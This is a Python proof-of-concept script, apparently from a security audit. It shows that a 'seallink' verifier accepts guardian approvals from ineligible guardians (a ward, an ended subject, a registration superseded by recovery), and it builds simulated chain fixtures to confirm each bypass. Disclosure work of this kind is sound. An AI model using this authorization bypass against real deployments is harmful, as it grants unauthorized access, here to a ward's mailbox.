#!/usr/bin/env python3
"""
PoC 02 [HIGH]: Missing Origin/Ward/End/0x0c-Recovery Gate on Guardians in
  - Tier1Verifier._verify_guardian_incoming_assent() (seallink_verifier.py:3394-3412)
  - Tier1Verifier.verify_ward_approvals()            (seallink_verifier.py:5575-5590)

Normative requirement (SPEC-04 §3.1 item 4, SL-ORIG-012):
  "Only an autonomous actor MAY hold a guardianship slot."
  "An eternal seallink-end/1 record spending status_seal terminally ... refuses all
   future admission (SUBJECT_ENDED)."

Bug:
  1. _verify_guardian_incoming_assent() NEVER calls _verify_rebound_pin() and NEVER
     checks whether the incoming guardian is a non-emancipated ward, SUBJECT_ENDED,
     or has a 0x0b compromise break on its link.grant policy.
  2. verify_ward_approvals() ONLY calls _verify_rebound_pin() inside
     `if gnrec.get("_voluntary_rebinds"):`, and even then omits BOTH
     `enforce_origin_if_bound=True` AND `forbid_ward=True`.

Result (all 3 cases confirmed against Tier1Verifier with full Draft 2020-12 schemas):
  - Case A: A non-emancipated WARD (id/parent-a carrying link.origin -> ward origin)
    is admitted into a guardianship slot AND its autonomous guardian_approvals[]
    signature is ADMITTED by verify_ward_approvals()!
  - Case B: A SUBJECT_ENDED guardian (status_seal spent by confirmed seallink-end/1)
    is STILL ADMITTED by verify_ward_approvals()!
  - Case C: A guardian whose registration R1 was superseded by confirmed 0x0c
    catastrophic recovery to R2 is STILL ADMITTED under compromised R1!
"""
from __future__ import annotations

import copy
import sys
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT / "tools"))

import build_refusal_matrix as rm
import seallink_ref as sl
import seallink_verifier as sv

GENESIS_MAIN = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"


def _h32(label: str) -> str:
    return sl.sha256(f"poc02:{label}".encode()).hex()


def _spk(pol: dict) -> str:
    return sl.compile_script_policy(pol)[0].hex()


def _attach_origin_to_parent(
    fx: dict,
    *,
    mode: str,  # "ward" | "ended" | "recovered_0x0c"
) -> tuple[dict, dict, str]:
    """Attach a valid confirmed origin certificate to id/parent-a on chain."""
    chain = copy.deepcopy(fx["chain"])
    keys = fx["_keys"]
    cr_pin = fx["trusted_origin_issuer_pins"][0]
    cr_cred_sk = keys["reg_cred"]["sk"]
    cr_cred_pol = {"m": 1, "pks": [keys["reg_cred"]["xonly"]]}

    pa_rec = chain["names"]["id/parent-a"]
    pa_reg = pa_rec["registration"]
    pa_own_pol = pa_rec["updates"][-1]["owner_policy"]

    # Create fresh origin seals for id/parent-a's origin
    b_pol = {"kind": "key", "pk": sl.compressed_pubkey(sl.deterministic_privkey(f"poc02-{mode}-bseal"))}
    s_pol = {"kind": "key", "pk": sl.compressed_pubkey(sl.deterministic_privkey(f"poc02-{mode}-sseal"))}
    b_tx, s_tx = _h32(f"{mode}-b-tx"), _h32(f"{mode}-s-tx")
    chain["txs"][b_tx] = {"confirmed_height": 748550, "outputs": {"0": {"script_pubkey_hex": _spk(b_pol)}}}
    chain["txs"][s_tx] = {"confirmed_height": 748550, "outputs": {"0": {"script_pubkey_hex": _spk(s_pol)}}}

    disp_pk = sl.compressed_pubkey(sl.deterministic_privkey(f"poc02-{mode}-disp"))
    arb_pk = sl.compressed_pubkey(sl.deterministic_privkey(f"poc02-{mode}-arb"))
    chal_pk = sl.compressed_pubkey(sl.deterministic_privkey(f"poc02-{mode}-chal"))
    both_pol = {"kind": "branch", "template": "both_of_2", "keys": sl.canonical_branch_pair(disp_pk, arb_pk)}

    origin_p: dict = {
        "binding_seal": {"script_policy": b_pol, "txid": b_tx, "vout": 0},
        "claims": {
            "intended_name": "id/parent-a",
            "intended_owner_policy": pa_own_pol,
        },
        "genesis": GENESIS_MAIN,
        "issuer": {**cr_pin, "role_policy": cr_cred_pol},
        "name_recovery": {"mode": "none"},
        "network": "main",
        "origin_class": "agent",
        "request_sha256": _h32(f"{mode}-req"),
        "status_seal": {"script_policy": s_pol, "txid": s_tx, "vout": 0},
        "subject_initial_key": sl.xonly_pubkey(sl.deterministic_privkey(f"poc02-{mode}-subj")),
        "type": "seallink-origin/1",
    }

    if mode == "ward":
        r_tx, rec_tx, v1_tx = _h32("ward-r-tx"), _h32("ward-rec-tx"), _h32("ward-v1-tx")
        for txid in (r_tx, rec_tx, v1_tx):
            chain["txs"][txid] = {"confirmed_height": 748550, "outputs": {"0": {"script_pubkey_hex": _spk(both_pol)}}}
        origin_p["name_recovery"] = {
            "arbiter_pk": arb_pk,
            "delay_blocks": 144,
            "disposer_pk": disp_pk,
            "mode": "dual_party_delayed",
            "recovery_seal": {"script_policy": both_pol, "txid": rec_tx, "vout": 0},
        }
        origin_p["guardian_policy"] = {
            "appointment_delay_blocks": 144,
            "arbiter_pk": arb_pk,
            "challenger_pk": chal_pk,
            "disposer_pk": disp_pk,
            "quorums": {
                "contract_assent": {"den": 1, "min": 1, "num": 1},
                "custody_change": {"den": 1, "min": 1, "num": 1},
                "effect_grant": {"den": 1, "min": 1, "num": 1},
                "routine_read": {"den": 1, "min": 1, "num": 1},
            },
            "revision": 1,
            "revision_size": 1,
            "roster_seal": {"script_policy": both_pol, "txid": r_tx, "vout": 0},
            "slots": [{
                "initial_guardian_commitment": _h32("ward-init-g"),
                "slot": 1,
                "vacant_utxo": {"txid": v1_tx, "vout": 0},
            }],
        }
    elif mode == "recovered_0x0c":
        rec_tx = _h32("rec-rec-tx")
        chain["txs"][rec_tx] = {"confirmed_height": 748550, "outputs": {"0": {"script_pubkey_hex": _spk(both_pol)}}}
        origin_p["name_recovery"] = {
            "arbiter_pk": arb_pk,
            "delay_blocks": 144,
            "disposer_pk": disp_pk,
            "mode": "dual_party_delayed",
            "recovery_seal": {"script_policy": both_pol, "txid": rec_tx, "vout": 0},
        }

    origin_env = sl.sign_envelope(origin_p, [cr_cred_sk])
    oid = sl.object_id(origin_p)
    o_anchor_tx = _h32(f"{mode}-o-anchor")
    chain["txs"][o_anchor_tx] = {
        "confirmed_height": 748600,
        "opreturn_hex": sl.encode_opreturn(0x09, sl.content_addr(origin_env)).hex(),
    }

    # Update id/parent-a's FIRSTUPDATE + UPDATE to commit link.origin = oid (mandatory for 0x0c)
    pa_nval = {"link": {"grant": keys["g1_gr"]["xonly"], "origin": oid}}
    chain["names"]["id/parent-a"] = sv.make_name_history(
        "id/parent-a", pa_reg, pa_own_pol, pa_nval, first_height=748610, update_height=748620
    )

    # Initial 0x0c binding for id/parent-a
    nb1 = {
        "binding_mode": "initial",
        "genesis": GENESIS_MAIN,
        "name": "id/parent-a",
        "network": "main",
        "origin_id": oid,
        "owner_policy": pa_own_pol,
        "registration": pa_reg,
        "seq": 1,
        "type": "seallink-name-binding/1",
    }
    nb1_tx = _h32(f"{mode}-nb1-tx")
    chain["txs"][nb1_tx] = {
        "confirmed_height": 748630,
        "inputs": [sv.make_segwit_input(b_tx, 0)],
        "opreturn_hex": sl.encode_opreturn(0x0c, sl.object_id(nb1)).hex(),
    }
    chain["txs"][b_tx]["outputs"]["0"]["spent_by_txid"] = nb1_tx
    chain.setdefault("registered_bindings", {})[f"{pa_reg['txid']}:{pa_reg['vout']}"] = oid

    ob_parent: dict = {
        "name_binding": nb1,
        "name_binding_txid": nb1_tx,
        "origin": origin_env,
        "origin_anchor_txid": o_anchor_tx,
    }

    if mode == "ended":
        end_p = {
            "basis_sha256": _h32("end-basis"),
            "genesis": GENESIS_MAIN,
            "issued_at": chain["now"] - 1000,
            "issuer": {**cr_pin, "role_policy": cr_cred_pol},
            "network": "main",
            "origin_id": oid,
            "reason": "dematerialization",
            "status_prev_outpoint": {"txid": s_tx, "vout": 0},
            "type": "seallink-end/1",
        }
        end_env = sl.sign_envelope(end_p, [cr_cred_sk])
        end_tx = _h32("ended-end-tx")
        chain["txs"][end_tx] = {
            "confirmed_height": 749200,
            "inputs": [sv.make_segwit_input(s_tx, 0)],
            "opreturn_hex": sl.encode_opreturn(0x09, sl.content_addr(end_env)).hex(),
        }
        chain["txs"][s_tx]["outputs"]["0"]["spent_by_txid"] = end_tx
        ob_parent["end_record"] = end_env
        ob_parent["end_anchor_txid"] = end_tx

    elif mode == "recovered_0x0c":
        pa2_own_pol = {"kind": "key", "pk": sl.compressed_pubkey(sl.deterministic_privkey("poc02-pa2-own"))}
        pa2_gr_sk = sl.deterministic_privkey("poc02-pa2-gr")
        pa2_reg = {"txid": _h32("pa2-reg"), "vout": 0}
        chain["names"]["id/parent-a-new"] = sv.make_name_history(
            "id/parent-a-new",
            pa2_reg,
            pa2_own_pol,
            {"link": {"grant": sl.xonly_pubkey(pa2_gr_sk), "origin": oid}},
            first_height=749100,
            update_height=749110,
        )
        nb2 = {
            "binding_mode": "recovery",
            "genesis": GENESIS_MAIN,
            "name": "id/parent-a-new",
            "network": "main",
            "next_recovery_policy": both_pol,
            "next_recovery_vout": 0,
            "origin_id": oid,
            "owner_policy": pa2_own_pol,
            "registration": pa2_reg,
            "seq": 2,
            "supersedes_binding_id": sl.object_id(nb1),
            "type": "seallink-name-binding/1",
        }
        nb2_tx = _h32("rec-nb2-tx")
        chain["txs"][nb2_tx] = {
            "confirmed_height": 749200,  # + 144 = 749344 << tip 750000 -> active!
            "inputs": [sv.make_segwit_input(rec_tx, 0)],
            "opreturn_hex": sl.encode_opreturn(0x0c, sl.object_id(nb2)).hex(),
            "outputs": {"0": {"script_pubkey_hex": _spk(both_pol)}},
        }
        chain["txs"][rec_tx]["outputs"]["0"]["spent_by_txid"] = nb2_tx
        ob_parent["recovery_bindings"] = [nb2]

    return chain, ob_parent, oid


def main() -> None:
    fx = rm._base_origin_fixture()
    verifier = sv.Tier1Verifier(
        pinned_network="main",
        pinned_genesis=GENESIS_MAIN,
        trusted_origin_issuer_pins=fx["trusted_origin_issuer_pins"],
    )

    ward_rec = fx["chain"]["names"]["id/child-leo"]
    ward_reg = ward_rec["registration"]
    ward_own_pol = ward_rec["updates"][-1]["owner_policy"]
    # routine_read grant for ward id/child-leo requires 1-of-2 active slots (Slot 1 = id/parent-a)
    recent_blk = _h32("recent-blk")
    g_seal_pol = {"kind": "key", "pk": sl.compressed_pubkey(sl.deterministic_privkey("poc02-gseal"))}
    grant_p = {
        "capabilities": [{"action": "mail/list", "target": "mailbox:id/child-leo:inbox"}],
        "executor": {"key": sl.xonly_pubkey(sl.deterministic_privkey("poc02-exec")), "name": "id/mail-a"},
        "genesis": GENESIS_MAIN,
        "guardian_context": {
            "event_class": "routine_read",
            "origin_id": fx["_origin_id"],
            "revision": 1,
            "ward_name": "id/child-leo",
        },
        "issuer": {"name": "id/child-leo", "owner_policy": ward_own_pol, "registration": ward_reg},
        "network": "main",
        "not_after_height": 760000,
        "not_before_height": 749000,
        "recent_block": recent_blk,
        "recipient": {"key": sl.xonly_pubkey(sl.deterministic_privkey("poc02-rcpt")), "mode": "key"},
        "revocation": {
            "construction": "W",
            "kind": "revocable",
            "mode": "seal",
            "seal": {"script_policy": g_seal_pol, "txid": _h32("gseal"), "vout": 0},
        },
        "type": "seallink-grant/1",
    }
    grant_env = sl.sign_guardian_envelope(
        grant_p,
        [{
            "guardian_name": "id/parent-a",
            "revision": 1,
            "signers": [fx["_keys"]["g1_gr"]["sk"]],
            "slot": 1,
        }],
    )
    ok_w, w_res = verifier._verify_object_wire(grant_env, expected_type="seallink-grant/1")
    assert ok_w, f"grant_env wire failed: {w_res}"

    for mode, desc in [
        ("ward", "Non-emancipated WARD (capacity='ward') acting as guardian"),
        ("ended", "SUBJECT_ENDED actor (seallink-end/1 spent status_seal) acting as guardian"),
        ("recovered_0x0c", "Compromised old registration superseded by 0x0c recovery acting as guardian"),
    ]:
        ch_raw, ob_parent, parent_oid = _attach_origin_to_parent(fx, mode=mode)
        ch_raw.setdefault("blocks", {})[recent_blk] = 749990
        chain = sv.ChainView(ch_raw)

        # 1. Confirm id/parent-a's true origin status directly
        p_wst, p_err = verifier.verify_origin_and_status(ob_parent, chain)
        print(
            f"\n[{mode}] Direct check on id/parent-a origin: "
            f"capacity={p_wst['capacity'] if p_wst else None}, err={p_err}, "
            f"effective_name={p_wst['effective_binding']['name'] if p_wst else None}"
        )
        if mode == "ward":
            assert p_wst is not None and p_wst["capacity"] == "ward"
        elif mode == "ended":
            assert p_err == "SUBJECT_ENDED"
        elif mode == "recovered_0x0c":
            assert p_wst is not None and p_wst["effective_binding"]["name"] == "id/parent-a-new"

        # 2. Verify ward id/child-leo origin status -> Slot 1 (id/parent-a) is ACCEPTED as active!
        c_wst, c_err = verifier.verify_origin_and_status(fx["origin_bundle"], chain)
        assert c_err is None and c_wst is not None and c_wst["slots"][1]["state"] == "active", (c_err, c_wst)

        # 3. Verify ward grant approvals via verify_ward_approvals() passing BOTH origin bundles!
        ok_wa, err_wa, det_wa = verifier.verify_ward_approvals(
            grant_env,
            c_wst,
            chain,
            origin_bundles_by_oid={
                fx["_origin_id"]: fx["origin_bundle"],
                parent_oid: ob_parent,
            },
        )
        print(f"[{mode}] verify_ward_approvals ({desc}): ok={ok_wa}, err={err_wa}, details={det_wa}")
        assert ok_wa, f"Expected exploit ADMIT for {mode}, got err={err_wa}"

    print("\nCONFIRMED HIGH: Ward, SUBJECT_ENDED, and 0x0c-superseded guardians all bypass _verify_guardian_incoming_assent() & verify_ward_approvals()!")


if __name__ == "__main__":
    main()
